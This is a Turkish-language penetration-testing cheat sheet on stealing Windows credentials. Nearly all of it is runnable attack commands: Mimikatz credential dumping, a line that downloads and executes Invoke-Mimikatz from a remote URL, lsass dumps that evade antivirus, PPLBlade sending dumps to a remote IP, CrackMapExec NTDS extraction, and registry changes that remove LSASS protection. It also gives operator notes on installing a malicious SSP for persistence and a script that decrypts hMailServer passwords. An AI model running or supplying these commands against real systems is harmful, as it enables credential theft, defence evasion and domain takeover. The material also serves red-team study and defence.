# <span class="translation-source-anchor" id="stealing-windows-credentials"></span>Windows Kimlik Bilgilerini Çalma

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="credentials-mimikatz"></span>Mimikatz Kimlik Bilgileri

```bash
#Elevate Privileges to extract the credentials
privilege::debug #This should give am error if you are Admin, butif it does, check if the SeDebugPrivilege was removed from Admins
token::elevate
#Extract from lsass (memory)
sekurlsa::logonpasswords
#Extract from lsass (service)
lsadump::lsa /inject
#Extract from SAM
lsadump::sam
#One liner
mimikatz "privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam" "lsadump::cache" "sekurlsa::ekeys" "exit"
```

**Mimikatz’in yapabileceği diğer şeyleri** [**bu sayfada**](credentials-mimikatz.md) bulabilirsiniz.

### Invoke-Mimikatz

```bash
IEX (New-Object System.Net.Webclient).DownloadString('https://raw.githubusercontent.com/clymb3r/PowerShell/master/Invoke-Mimikatz/Invoke-Mimikatz.ps1')
Invoke-Mimikatz -DumpCreds #Dump creds from memory
Invoke-Mimikatz -Command '"privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam" "lsadump::cache" "sekurlsa::ekeys" "exit"'
```

[**Bazı olası kimlik bilgisi korumaları hakkında buradan bilgi edinin.**](credentials-protections.md) **Bu korumalar, Mimikatz'ın bazı kimlik bilgilerini çıkarmasını önleyebilir.**

## <span class="translation-source-anchor" id="credentials-with-meterpreter"></span>Meterpreter ile Kimlik Bilgileri

Kurban sistemde **parolaları ve karmaları aramak** için oluşturduğum [**Kimlik Bilgileri Eklentisi'ni**](https://github.com/carlospolop/MSF-Credentials) **kullanın.**

```bash
#Credentials from SAM
post/windows/gather/smart_hashdump
hashdump

#Using kiwi module
load kiwi
creds_all
kiwi_cmd "privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam"

#Using Mimikatz module
load mimikatz
mimikatz_command -f "sekurlsa::logonpasswords"
mimikatz_command -f "lsadump::lsa /inject"
mimikatz_command -f "lsadump::sam"
```

## <span class="translation-source-anchor" id="bypassing-av"></span>AV'yi Atlatma

### Procdump + Mimikatz

[**SysInternals** ](https://docs.microsoft.com/en-us/sysinternals/downloads/sysinternals-suite)**tarafından sunulan** **Procdump** meşru bir Microsoft aracı olduğundan Defender tarafından algılanmaz.\
Bu aracı **lsass sürecinin dökümünü almak**, **dökümü indirmek** ve dökümden **kimlik bilgilerini yerel olarak** **çıkarmak** için kullanabilirsiniz.

[SharpDump](https://github.com/GhostPack/SharpDump)'ı da kullanabilirsiniz.

```bash:Dump lsass
#Local
C:\procdump.exe -accepteula -ma lsass.exe lsass.dmp
#Remote, mount https://live.sysinternals.com which contains procdump.exe
net use Z: https://live.sysinternals.com
Z:\procdump.exe -accepteula -ma lsass.exe lsass.dmp
# Get it from webdav
\\live.sysinternals.com\tools\procdump.exe -accepteula -ma lsass.exe lsass.dmp
```

```c:Extract credentials from the dump
//Load the dump
mimikatz # sekurlsa::minidump lsass.dmp
//Extract credentials
mimikatz # sekurlsa::logonPasswords
```

Bu işlem [SprayKatz](https://github.com/aas-n/spraykatz) ile otomatik olarak gerçekleştirilir: `./spraykatz.py -u H4x0r -p L0c4L4dm1n -t 192.168.1.0/24`

**Not**: Bazı **AV yazılımları** , **lsass.exe'nin dökümünü almak için procdump.exe kullanılmasını** **kötü amaçlı** olarak **algılayabilir** ; bunun nedeni **"procdump.exe" ve "lsass.exe" dizelerini** **algılamalarıdır**. Bu nedenle, lsass.exe'nin PID'sini procdump'a **argüman** olarak **geçirmek** , **"lsass.exe" adını** kullanmaya kıyasla daha **gizlidir** **lsass.exe adını.** **yerine** procdump'a

### <span class="translation-source-anchor" id="dumping-lsass-with-comsvcsdll"></span>**comsvcs.dll** ile lsass'ın dökümünü alma

`C:\Windows\System32` konumunda bulunan **comsvcs.dll** adlı DLL, çökme durumunda **süreç belleğinin dökümünü almaktan** sorumludur. Bu DLL, `rundll32.exe` kullanılarak çağrılmak üzere tasarlanmış **`MiniDumpW`** adlı bir **işlev** içerir.\
İlk iki argümanın kullanılması önemli değildir; ancak üçüncü argüman üç bileşene ayrılır. Dökümü alınacak sürecin kimliği ilk bileşeni, döküm dosyasının konumu ikinci bileşeni oluşturur; üçüncü bileşen ise kesinlikle **full** sözcüğü olmalıdır. Başka seçenek yoktur.\
Bu üç bileşen ayrıştırıldıktan sonra DLL, döküm dosyasını oluşturur ve belirtilen sürecin belleğini bu dosyaya aktarır.\
**comsvcs.dll** , procdump'ı yükleyip çalıştırmaya gerek kalmadan lsass sürecinin dökümünü almak için kullanılabilir. Bu yöntem ayrıntılı olarak [https://en.hackndo.com/remote-lsass-dump-passwords/](https://en.hackndo.com/remote-lsass-dump-passwords) adresinde açıklanmıştır.<sup>[[9]](#references)</sup>

Yürütme için aşağıdaki komut kullanılır:

```bash
rundll32.exe C:\Windows\System32\comsvcs.dll MiniDump <lsass pid> lsass.dmp full
```

**Bu süreci** [**lssasy**](https://github.com/Hackndo/lsassy) ile otomatikleştirebilirsiniz.

**Çağrı sırasına dayalı çağırma:** `rundll32.exe`, `MiniDump` adını kullanmak yerine aynı `comsvcs.dll` dışa aktarımını `#+000024` olarak çağırabilir. Bildirilen durumda `tasklist` ve `find`, LSASS PID'sini belirledi. Bu, LSASS'i dökmek için gereken erişimi değil, komut satırını değiştirir. Çıktı dosyasının `.dmp` uzantısına sahip olması gerekmez.<sup>[[19]](#references)</sup>

```cmd
rundll32.exe C:\Windows\System32\comsvcs.dll,#+000024 <lsass_pid> C:\Windows\Temp\lsass.dmp full
```

### <span class="translation-source-anchor" id="dumping-lsass-with-task-manager"></span>**Task Manager ile lsass dökümü alma**

1. Görev çubuğuna sağ tıklayın ve Görev Yöneticisi'ne tıklayın
2. Daha fazla ayrıntı'ya tıklayın
3. İşlemler sekmesinde "Local Security Authority Process" işlemini bulun
4. "Local Security Authority Process" işlemine sağ tıklayın ve "Create dump file" seçeneğine tıklayın.

### <span class="translation-source-anchor" id="dumping-lsass-with-procdump"></span>procdump ile lsass dökümü alma

[Procdump](https://docs.microsoft.com/en-us/sysinternals/downloads/procdump), [sysinternals](https://docs.microsoft.com/en-us/sysinternals/) paketinin bir parçası olan ve Microsoft tarafından imzalanmış bir ikili dosyadır.

Önceden alınmış tam sistem çökme dökümü veya erişilebilir bir kullanıcı klasöründe bulunan sıkıştırılmış kopyası, çevrimdışı analiz için kimlik bilgisi verileri içerebilir. `MEMORY.DMP` ve `MEMORY.7z` gibi dosya adları yalnızca inceleme için ipucu niteliğindedir: kaynağını ve erişimi doğrulayın; kullanılabilir veya güncel kimlik bilgileri içerdiğini varsaymayın.

```
Get-Process -Name LSASS
.\procdump.exe -ma 608 lsass.dmp
```

## <span class="translation-source-anchor" id="offline-credential-extraction-from-vm-snapshots"></span>VM anlık görüntülerinden çevrimdışı kimlik bilgisi çıkarma

Okunabilir bir VM yedeği, çalışan konuk sisteme veya LSASS'a erişim olmasa bile kaydedilmiş bir **konuk bellek görüntüsü** içerebilir. VMware için `.vmsn` anlık görüntü meta verilerini ve varsa eşlik eden `.vmem` dosyasını belirleyin; bunların hiçbirini `.vmdk` disk görüntüsüyle karıştırmayın. `VMkatz`, anlık görüntü veya VM dizini girdilerini ayrıştırır ve konuk belleğinden karmalar ve biletler gibi [Windows oturum açma oturumu kimlik bilgilerini](credentials-mimikatz.md) kurtarabilir. Ayrıca SAM/LSA verileri için sanal diskleri de inceleyebilir. Ön koşul yedek dosyalarına erişimdir; çalışan VM'de hata ayıklama haklarına sahip olmak değil.<sup>[[17]](#references)[[18]](#references)</sup>

```bash
vmkatz snapshot.vmsn
vmkatz --disk disk.vmdk snapshot.vmsn   # Resolve paged-out data when a disk is available
vmkatz /path/to/vm-directory/          # Discover supported VM files
```

Checkpoint'teki örnekte, bağımsız bir VM anlık görüntüsünden **yerel** Yönetici NT karması kurtarıldı. Etki alanında kimlik doğrulaması ancak parola yeniden kullanımının ayrıca doğrulanmasının ardından gerçekleşti; yedekten alınan yerel bir karma, kendiliğinden etki alanı kimlik bilgisi değildir. Bellek kısıtlı bir ana bilgisayarda VMkatz sayfaları artımlı olarak tarayıp serbest bırakabilir; ancak anlık görüntüyü daha büyük bir analiz ana bilgisayarına kopyalamak yine de daha uygun olabilir.<sup>[[17]](#references)[[18]](#references)</sup>

## <span class="translation-source-anchor" id="dumpin-lsass-with-pplblade"></span>PPLBlade ile lsass dökümü alma

[**PPLBlade**](https://github.com/tastypepperoni/PPLBlade), bellek dökümünü gizleyebilen ve diske kaydetmeden uzak iş istasyonlarına aktarabilen bir Korumalı İşlem Döküm Aracıdır.

**Temel işlevler**:

1. PPL korumasını atlatma
2. Defender'ın imza tabanlı algılama mekanizmalarından kaçınmak için bellek döküm dosyalarını gizleme
3. Bellek dökümünü diske kaydetmeden RAW ve SMB yükleme yöntemleriyle yükleme (dosyasız döküm)

```bash
PPLBlade.exe --mode dump --name lsass.exe --handle procexp --obfuscate --dumpmode network --network raw --ip 192.168.1.17 --port 1234
```

## <span class="translation-source-anchor" id="lalsdumper--ssp-based-lsass-dumping-without-minidumpwritedump"></span>LalsDumper – MiniDumpWriteDump kullanmadan SSP tabanlı LSASS dökümü alma

Ink Dragon, `MiniDumpWriteDump` işlevini hiç çağırmayan ve böylece bu API üzerindeki EDR kancalarını devre dışı bırakan, **LalsDumper** adını verdiği üç aşamalı bir döküm aracı kullanıyor:<sup>[[3]](#references)</sup>

1. **1. aşama yükleyicisi (`lals.exe`)** – `fdp.dll` içinde 32 küçük `d` karakterinden oluşan bir yer tutucu arar, bunu `rtu.txt` dosyasının mutlak yolu ile değiştirir, yamalanmış DLL'yi `nfdp.dll` olarak kaydeder ve `AddSecurityPackageA("nfdp","fdp")` çağrısını yapar. Böylece **LSASS** , kötü amaçlı DLL'yi yeni bir Güvenlik Destek Sağlayıcısı (SSP) olarak yüklemeye zorlanır.
2. **LSASS içindeki 2. aşama** – LSASS `nfdp.dll` dosyasını yüklediğinde DLL, `rtu.txt` dosyasını okur, her baytı `0x20` ile XOR işleminden geçirir ve yürütmeyi devretmeden önce kodu çözülmüş blob'u belleğe eşler.
3. **3. aşama döküm aracı** – belleğe eşlenen yük, karma API adlarından çözümlenen **doğrudan sistem çağrılarını** kullanarak MiniDump mantığını yeniden uygular (`seed = 0xCD7815D6; h ^= (ch + ror32(h,8))`). `Tom` adlı özel bir dışa aktarma, `%TEMP%\<pid>.ddt` dosyasını açar, sıkıştırılmış LSASS dökümünü dosyaya aktarır ve tanıtıcıyı kapatır; böylece dışarı sızdırma işlemi daha sonra gerçekleştirilebilir.

Operatör notları:

* `lals.exe`, `fdp.dll`, `nfdp.dll` ve `rtu.txt` dosyalarını aynı dizinde tutun. 1. aşama, sabit kodlanmış yer tutucuyu `rtu.txt` dosyasının mutlak yolu ile değiştirir; bu nedenle dosyaları ayırmak zinciri bozar.
* Kayıt işlemi, `nfdp` değerinin `HKLM\SYSTEM\CurrentControlSet\Control\Lsa\Security Packages` konumuna eklenmesiyle yapılır. Her önyüklemede LSASS'nin SSP'yi yeniden yüklemesini sağlamak için bu değeri kendiniz ekleyebilirsiniz.
* `%TEMP%\*.ddt` dosyaları sıkıştırılmış dökümlerdir. Dosyaları yerel olarak açın, ardından kimlik bilgilerini çıkarmak için Mimikatz/Volatility araçlarına verin.
* `lals.exe`'yi çalıştırmak için `AddSecurityPackageA` çağrısının başarılı olması amacıyla yönetici/SeTcb izinleri gerekir; çağrı döndüğünde LSASS, zararlı SSP'yi şeffaf biçimde yükler ve 2. aşamayı yürütür.
* DLL'yi diskten silmek, onu LSASS'den kaldırmaz. Kayıt defteri girdisini silip LSASS'yi yeniden başlatın (bilgisayarı yeniden başlatın) ya da uzun süreli kalıcılık için bırakın.

## CrackMapExec

### <span class="translation-source-anchor" id="dump-sam-hashes"></span>SAM karmalarını dök

```
cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --sam
```

### <span class="translation-source-anchor" id="dump-lsa-secrets"></span>LSA sırlarını dök

```
cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --lsa
```

### <span class="translation-source-anchor" id="dump-the-ntdsdit-from-target-dc"></span>Hedef DC'den NTDS.dit dosyasını dök

```
cme smb 192.168.1.100 -u UserNAme -p 'PASSWORDHERE' --ntds
#~ cme smb 192.168.1.100 -u UserNAme -p 'PASSWORDHERE' --ntds vss
```

### <span class="translation-source-anchor" id="dump-the-ntdsdit-password-history-from-target-dc"></span>Hedef DC'den NTDS.dit parola geçmişini dök

```
#~ cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --ntds-history
```

### <span class="translation-source-anchor" id="show-the-pwdlastset-attribute-for-each-ntdsdit-account"></span>Her NTDS.dit hesabı için pwdLastSet özniteliğini göster

```
#~ cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --ntds-pwdLastSet
```

## <span class="translation-source-anchor" id="stealing-sam--system"></span>SAM ve SYSTEM dosyalarını çalma

Bu dosyalar _C:\windows\system32\config\SAM_ ve _C:\windows\system32\config\SYSTEM._ konumlarında **bulunmalıdır** . Ancak **korumalı oldukları için bunları sıradan bir şekilde kopyalayamazsınız** .

### <span class="translation-source-anchor" id="from-registry"></span>Kayıt Defterinden

Bu dosyaları çalmanın en kolay yolu, kayıt defterinden bir kopyasını almaktır:

```
reg save HKLM\sam sam
reg save HKLM\system system
reg save HKLM\security security
```

Bu dosyaları Kali makinenize **indirin** ve **hash'leri çıkarın** :

```
samdump2 SYSTEM SAM
impacket-secretsdump -sam sam -security security -system system LOCAL
```

### <span class="translation-source-anchor" id="volume-shadow-copy"></span>Birim Gölge Kopyası

Bu hizmeti kullanarak korumalı dosyaları kopyalayabilirsiniz. Yönetici olmanız gerekir.

Okunabilir bir ağ paylaşımında zaten kullanıma sunulmuş anlık görüntüleri kullanan farklı bir iş akışı için [SMB Previous Versions](../../network-services-pentesting/pentesting-smb/#read-previous-versions-exposed-by-a-share) bölümüne bakın.

#### <span class="translation-source-anchor" id="using-vssadmin"></span>vssadmin kullanımı

vssadmin ikili dosyası yalnızca Windows Server sürümlerinde kullanılabilir.

```bash
vssadmin create shadow /for=C:
#Copy SAM
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\system32\config\SAM C:\Extracted\SAM
#Copy SYSTEM
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\system32\config\SYSTEM C:\Extracted\SYSTEM
#Copy ntds.dit
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\ntds\ntds.dit C:\Extracted\ntds.dit

# You can also create a symlink to the shadow copy and access it
mklink /d c:\shadowcopy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\
```

Ancak aynı işlemi **Powershell** üzerinden de yapabilirsiniz. Aşağıda **SAM dosyasının nasıl kopyalanacağına** dair bir örnek verilmiştir (kullanılan sabit disk "C:" sürücüsüdür ve dosya C:\users\Public konumuna kaydedilir); ancak bunu korumalı herhangi bir dosyayı kopyalamak için kullanabilirsiniz:

```bash
$service=(Get-Service -name VSS)
if($service.Status -ne "Running"){$notrunning=1;$service.Start()}
$id=(gwmi -list win32_shadowcopy).Create("C:\","ClientAccessible").ShadowID
$volume=(gwmi win32_shadowcopy -filter "ID='$id'")
cmd /c copy "$($volume.DeviceObject)\windows\system32\config\sam" C:\Users\Public
cmd /c copy "$($volume.DeviceObject)\windows\system32\config\system" C:\Users\Public
cmd /c copy "$($volume.DeviceObject)\windows\ntds\ntds.dit" C:\Users\Public
$volume.Delete();if($notrunning -eq 1){$service.Stop()}
```

Kitaptan alınan kod: [https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html](https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html)<sup>[[7]](#references)</sup>

### Invoke-NinjaCopy

Son olarak, SAM, SYSTEM ve ntds.dit dosyalarının kopyasını oluşturmak için [**PS script Invoke-NinjaCopy**](https://github.com/PowerShellMafia/PowerSploit/blob/master/Exfiltration/Invoke-NinjaCopy.ps1) aracını da kullanabilirsiniz.

```bash
Invoke-NinjaCopy.ps1 -Path "C:\Windows\System32\config\sam" -LocalDestination "c:\copy_of_local_sam"
```

## <span class="translation-source-anchor" id="active-directory-credentials---ntdsdit"></span>**Active Directory kimlik bilgileri - NTDS.dit**

**NTDS.dit** dosyası, kullanıcı nesneleri, gruplar ve bunların üyelikleri hakkındaki önemli verileri barındıran **Active Directory**'nin kalbi olarak bilinir. Etki alanı kullanıcılarının **parola hash'leri** bu dosyada saklanır. Bu dosya bir **Extensible Storage Engine (ESE)** veritabanıdır ve **_%SystemRoom%/NTDS/ntds.dit_** konumunda bulunur.

Bu veritabanında üç temel tablo bulunur:

- **Data Table**: Bu tablo, kullanıcılar ve gruplar gibi nesnelere ilişkin ayrıntıları depolar.
- **Link Table**: Grup üyelikleri gibi ilişkileri takip eder.
- **SD Table**: Her nesnenin **güvenlik tanımlayıcıları** burada tutulur; böylece depolanan nesnelerin güvenliği ve erişim denetimi sağlanır.

Christoffer Andersson'ın veritabanı katmanıyla ilgili araştırması, bu tabloları ve sürüme özgü davranışlarını daha ayrıntılı biçimde belgeliyor.<sup>[[8]](#references)</sup>

Windows, bu dosyayla etkileşim kurmak için _Ntdsa.dll_ kullanır; bu dosya _lsass.exe_ tarafından kullanılır. Ardından, **NTDS.dit** dosyasının bir **bölümü** **`lsass`** belleğinde bulunabilir (önbellek kullanımının performansı artırması sayesinde, muhtemelen en son erişilen verileri bulabilirsiniz **önbellek**).

#### <span class="translation-source-anchor" id="decrypting-the-hashes-inside-ntdsdit"></span>NTDS.dit içindeki hash'lerin şifresini çözme

Hash üç kez şifrelenir:

1. Parola Şifreleme Anahtarının (**PEK**) şifresini **BOOTKEY** ve **RC4** kullanarak çözün.
2. **hash** 'i **PEK** ve **RC4** kullanarak çöz.
3. **hash** 'i **DES** kullanarak çöz.

**PEK** , **her etki alanı denetleyicisinde aynı değere** sahiptir; ancak etki alanı denetleyicisine özgü **şifrelenmiş** olarak **NTDS.dit** içinde bulunur **BOOTKEY** ile bu etki alanı denetleyicisinin **SYSTEM** kayıt kovanı kullanılarak şifrelenmiştir. Bu nedenle kimlik bilgilerini çıkarmak için hem **NTDS.dit** hem de **SYSTEM** (`C:\Windows\System32\config\SYSTEM`) gerekir.

Ayrı bir [çekirdek tanıtıcı tablosu yönlendirme tekniği](../../binary-exploitation/windows-kernel-exploitation/file-handle-table-object-redirection.md), VSS olmadan açık durumdaki bir NTDS dosya nesnesini kopyalayabilir; ancak etki alanı denetleyicisinde rastgele bir çekirdek okuma/yazma ilkeli gerektirir.<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="copying-ntdsdit-using-ntdsutil"></span>Ntdsutil kullanarak NTDS.dit'i kopyalama

Windows Server 2008'den beri kullanılabilir.

```bash
ntdsutil "ac i ntds" "ifm" "create full c:\copy-ntds" quit quit
```

**ntds.dit** dosyasını kopyalamak için [**birim gölge kopyası**](#stealing-sam-and-system) yöntemini de kullanabilirsiniz. **SYSTEM dosyasının** da bir kopyasına ihtiyacınız olacağını unutmayın (yine [**kayıt defterinden dökümünü alın veya birim gölge kopyası**](#stealing-sam-and-system) yöntemini kullanın).

### <span class="translation-source-anchor" id="extracting-hashes-from-ntdsdit"></span>**NTDS.dit'ten hash'leri çıkarma**

**NTDS.dit** ve **SYSTEM** dosyalarını **edindikten** sonra, hash'leri **çıkarmak** için _secretsdump.py_ gibi araçları kullanabilirsiniz:

```bash
secretsdump.py LOCAL -ntds ntds.dit -system SYSTEM -outputfile credentials.txt
```

Geçerli bir etki alanı yöneticisi kullanıcısıyla **hash'leri otomatik olarak** da çıkarabilirsiniz:

```
secretsdump.py -just-dc-ntlm <DOMAIN>/<USER>@<DOMAIN_CONTROLLER>
```

**Büyük NTDS.dit dosyaları** için gosecretsdump kullanarak çıkarmanız önerilir: [gosecretsdump](https://github.com/c-sto/gosecretsdump).

Son olarak, **metasploit modülünü** de kullanabilirsiniz: _post/windows/gather/credentials/domain_hashdump_ veya **mimikatz** `lsadump::lsa /inject`

### <span class="translation-source-anchor" id="extracting-domain-objects-from-ntdsdit-to-an-sqlite-database"></span>**Etki alanı nesnelerini NTDS.dit'ten bir SQLite veritabanına çıkarma**

NTDS nesneleri [ntdsdotsqlite](https://github.com/almandin/ntdsdotsqlite) ile bir SQLite veritabanına çıkarılabilir. Yalnızca gizli bilgiler değil, ham NTDS.dit dosyası zaten alındığında daha fazla bilgi çıkarmak için tüm nesneler ve öznitelikleri de çıkarılır.

```
ntdsdotsqlite ntds.dit -o ntds.sqlite --system SYSTEM.hive
```

`SYSTEM` kayıt kovanı isteğe bağlıdır, ancak gizli bilgilerin (NT ve LM hash'leri, düz metin parolalar, Kerberos veya güven anahtarları gibi ek kimlik bilgileri, NT ve LM parola geçmişleri) şifresini çözmeye olanak tanır. Diğer bilgilerin yanı sıra şu veriler çıkarılır: hash'leriyle birlikte kullanıcı ve makine hesapları, UAC bayrakları, son oturum açma ve parola değiştirme zaman damgaları, hesap açıklamaları, adlar, UPN, SPN, gruplar ve özyinelemeli üyelikler, organizasyon birimlerinin ağacı ve üyelikleri, türleri, yönleri ve öznitelikleriyle birlikte güvenilen etki alanları...

## Lazagne

İkili dosyayı [buradan](https://github.com/AlessandroZ/LaZagne/releases) indirin. Bu ikili dosyayla çeşitli yazılımlardan kimlik bilgilerini çıkarabilirsiniz.

```
lazagne.exe all
```

## <span class="translation-source-anchor" id="other-tools-for-extracting-credentials-from-sam-and-lsass"></span>SAM ve LSASS'ten kimlik bilgilerini çıkarmaya yönelik diğer araçlar

### <span class="translation-source-anchor" id="windows-credentials-editor-wce"></span>Windows Kimlik Bilgileri Düzenleyicisi (WCE)

Bu araç, bellekten kimlik bilgilerini çıkarmak için kullanılabilir. Şuradan indirin: [http://www.ampliasecurity.com/research/windows-credentials-editor/](https://www.ampliasecurity.com/research/windows-credentials-editor/)

### fgdump

SAM dosyasından kimlik bilgilerini çıkarın

```
You can find this binary inside Kali, just do: locate fgdump.exe
fgdump.exe
```

### PwDump

SAM dosyasından kimlik bilgilerini çıkarın

```
You can find this binary inside Kali, just do: locate pwdump.exe
PwDump.exe -o outpwdump -x 127.0.0.1
type outpwdump
```

### PwDump7

Şuradan indirin:[ http://www.tarasco.org/security/pwdump_7](http://www.tarasco.org/security/pwdump_7) ve yalnızca **çalıştırın** ; parolalar çıkarılacaktır.

## <span class="translation-source-anchor" id="mining-idle-rdp-sessions-and-weakening-security-controls"></span>Boştaki RDP oturumlarını inceleme ve güvenlik denetimlerini zayıflatma

Ink Dragon’ın FinalDraft RAT’inde, teknikleri her kırmızı takım uzmanının işine yarayacak bir `DumpRDPHistory` görev modülü bulunur:<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="dumprdphistory-style-telemetry-collection"></span>DumpRDPHistory tarzı telemetri toplama

* **Giden RDP hedefleri** – `HKU\<SID>\SOFTWARE\Microsoft\Terminal Server Client\Servers\*` konumundaki her kullanıcı kovanını ayrıştırın. Her alt anahtar sunucu adını, `UsernameHint` değerini ve son yazma zaman damgasını saklar. FinalDraft mantığını PowerShell ile taklit edebilirsiniz:

  ```powershell
  Get-ChildItem HKU:\ | Where-Object { $_.Name -match "S-1-5-21" } | ForEach-Object {
      Get-ChildItem "${_.Name}\SOFTWARE\Microsoft\Terminal Server Client\Servers" -ErrorAction SilentlyContinue |
        ForEach-Object {
            $server = Split-Path $_.Name -Leaf
            $user = (Get-ItemProperty $_.Name).UsernameHint
            "OUT:$server:$user:$((Get-Item $_.Name).LastWriteTime)"
        }
  }
  ```

* **Gelen RDP kanıtları** – kimin bilgisayarı yönettiğini belirlemek için `Microsoft-Windows-TerminalServices-LocalSessionManager/Operational` günlüğünde **21** (başarılı oturum açma) ve **25** (bağlantı kesilmesi) Olay Kimliklerini sorgulayın:

  ```powershell
  Get-WinEvent -LogName "Microsoft-Windows-TerminalServices-LocalSessionManager/Operational" \
    | Where-Object { $_.Id -in 21,25 } \
    | Select-Object TimeCreated,@{n='User';e={$_.Properties[1].Value}},@{n='IP';e={$_.Properties[2].Value}}
  ```

Hangi Etki Alanı Yöneticisinin düzenli olarak bağlandığını öğrendikten sonra, **bağlantısı kesilmiş** oturumu hâlâ mevcutken LSASS dökümünü alın (LalsDumper/Mimikatz ile). CredSSP + NTLM geri dönüş mekanizması, doğrulayıcılarını ve belirteçlerini LSASS’te bırakır; bunlar daha sonra SMB/WinRM üzerinden yeniden oynatılarak `NTDS.dit` alınabilir veya etki alanı denetleyicilerinde kalıcılık sağlanabilir.

### <span class="translation-source-anchor" id="registry-downgrades-targeted-by-finaldraft"></span>FinalDraft’ın hedef aldığı Kayıt Defteri ayarlarını düşürme yöntemleri

Aynı implant, kimlik bilgilerini çalmayı kolaylaştırmak için çeşitli Kayıt Defteri anahtarlarını da değiştirir:<sup>[[3]](#references)</sup>

```cmd
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v DisableRestrictedAdmin /t REG_DWORD /d 1 /f
reg add HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v DSRMAdminLogonBehavior /t REG_DWORD /d 2 /f
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v RunAsPPL /t REG_DWORD /d 0 /f
```

* `DisableRestrictedAdmin=1`, gelen RDP bağlantıları için Restricted Admin’i devre dışı bırakır; bu, o kipte karma değerinin geçirilmesini **etkinleştirmez** . Değerin `0` olarak ayarlanması hedefte Restricted Admin’e izin verir; ancak istemcinin `/RestrictedAdmin` isteğinde bulunması veya Restricted Admin’i zorunlu kılan bir ilke kullanması gerekir.<sup>[[14]](#references)</sup> Tek başına bir karma, uzaktan yönetici hakları sağlamaz; bkz. [RDP kimlik doğrulama önkoşulları](../../network-services-pentesting/pentesting-rdp.md).<sup>[[15]](#references)</sup>
* `LocalAccountTokenFilterPolicy=1`, UAC belirteç filtrelemesini devre dışı bırakarak yerel yöneticilerin ağ üzerinden kısıtlanmamış belirteçler almasını sağlar.
* `DSRMAdminLogonBehavior=2`, DSRM yöneticisinin etki alanı denetleyicisi çevrimiçiyken oturum açmasına izin vererek saldırganlara yerleşik, yüksek ayrıcalıklı başka bir hesap sağlar.
* `RunAsPPL=0`, LSASS PPL korumalarını kaldırır ve LalsDumper gibi döküm araçlarının belleğe erişmesini kolaylaştırır.

## <span class="translation-source-anchor" id="hmailserver-configuration-credentials-post-compromise"></span>hMailServer yapılandırma kimlik bilgileri (sisteme sızma sonrasında)

Kurulum düzenine göre tam yapılandırma dosyalarını kontrol edin: `C:\Program Files\hMailServer\Bin\hMailServer.ini`, `C:\Program Files (x86)\hMailServer\Bin\hMailServer.ini` ve `C:\ProgramData\hMailServer\hMailServer.ini`. Okunabilir ve boş olmayan bir `[Security] AdministratorPassword=` değeri, hMailServer yönetici parolası karmasıdır; Windows Administrator parolasının kanıtı değildir. Bu kimlik bilgisi ele geçirilirse, Windows hesabına geçiş için parolanın tekrar kullanıldığının ve oturum açma haklarının bağımsız olarak doğrulanması gerekir.

SQL CE veritabanı kullanan kurulumlarda, INI dosyasındaki ayrı `[Database] Password=` değeri veritabanını korur. Eski kurulumlarda bu değer, statik `THIS_KEY_IS_NOT_SECRET` anahtarı ve 4 baytlık sözcük endian sırası değişimleriyle Blowfish kullanılarak şifrelenir. INI dosyasındaki onaltılık dizgeyi şu Python kod parçacığında kullanın:<sup>[[2]](#references)</sup>

Önce mevcut hesabın **hem INI dosyasını hem de karşılık gelen SQL CE `.sdf` veritabanını** okuyabildiğini doğrulayın. INI parolası veritabanını korur; veritabanında saklanan posta kutusu hesabı karmalarından ayrıdır. Kullanımdaki bir veritabanını inceleyecek veya yükseltecekseniz, canlı dosyayı değil **bir kopyasını** kullanın.

```python
from Crypto.Cipher import Blowfish
import binascii

def swap4(data):
    return b"".join(data[i:i+4][::-1] for i in range(0, len(data), 4))
enc_hex = "HEX_FROM_HMAILSERVER_INI"
enc = binascii.unhexlify(enc_hex)
key = b"THIS_KEY_IS_NOT_SECRET"
plain = swap4(Blowfish.new(key, Blowfish.MODE_ECB).decrypt(swap4(enc))).rstrip(b"\x00")
print(plain.decode())
```

Açık metin parolayla, dosya kilitlerini önlemek için SQL CE veritabanını kopyalayın, 32 bit sağlayıcıyı yükleyin ve karmaları sorgulamadan önce gerekirse yükseltin:

```powershell
Copy-Item "C:\Program Files (x86)\hMailServer\Database\hMailServer.sdf" C:\Windows\Temp\
Add-Type -Path "C:\Program Files (x86)\Microsoft SQL Server Compact Edition\v4.0\Desktop\System.Data.SqlServerCe.dll"
$engine = New-Object System.Data.SqlServerCe.SqlCeEngine("Data Source=C:\Windows\Temp\hMailServer.sdf;Password=[DBPASS]")
$engine.Upgrade("Data Source=C:\Windows\Temp\hMailServerUpgraded.sdf")
$conn = New-Object System.Data.SqlServerCe.SqlCeConnection("Data Source=C:\Windows\Temp\hMailServerUpgraded.sdf;Password=[DBPASS]"); $conn.Open()
$cmd = $conn.CreateCommand(); $cmd.CommandText = "SELECT accountaddress,accountpassword FROM hm_accounts"; $cmd.ExecuteReader()
```

`accountpassword` sütunu, hMailServer karma biçimini kullanır (hashcat modu `1421`). Kırılmış bir posta kutusu parolası, ancak yerel/etki alanı hesabında tekrar kullanılıyorsa ve bu hesap gerekli uzak oturum açma haklarına sahipse Windows kullanıcısına geçiş sağlar.

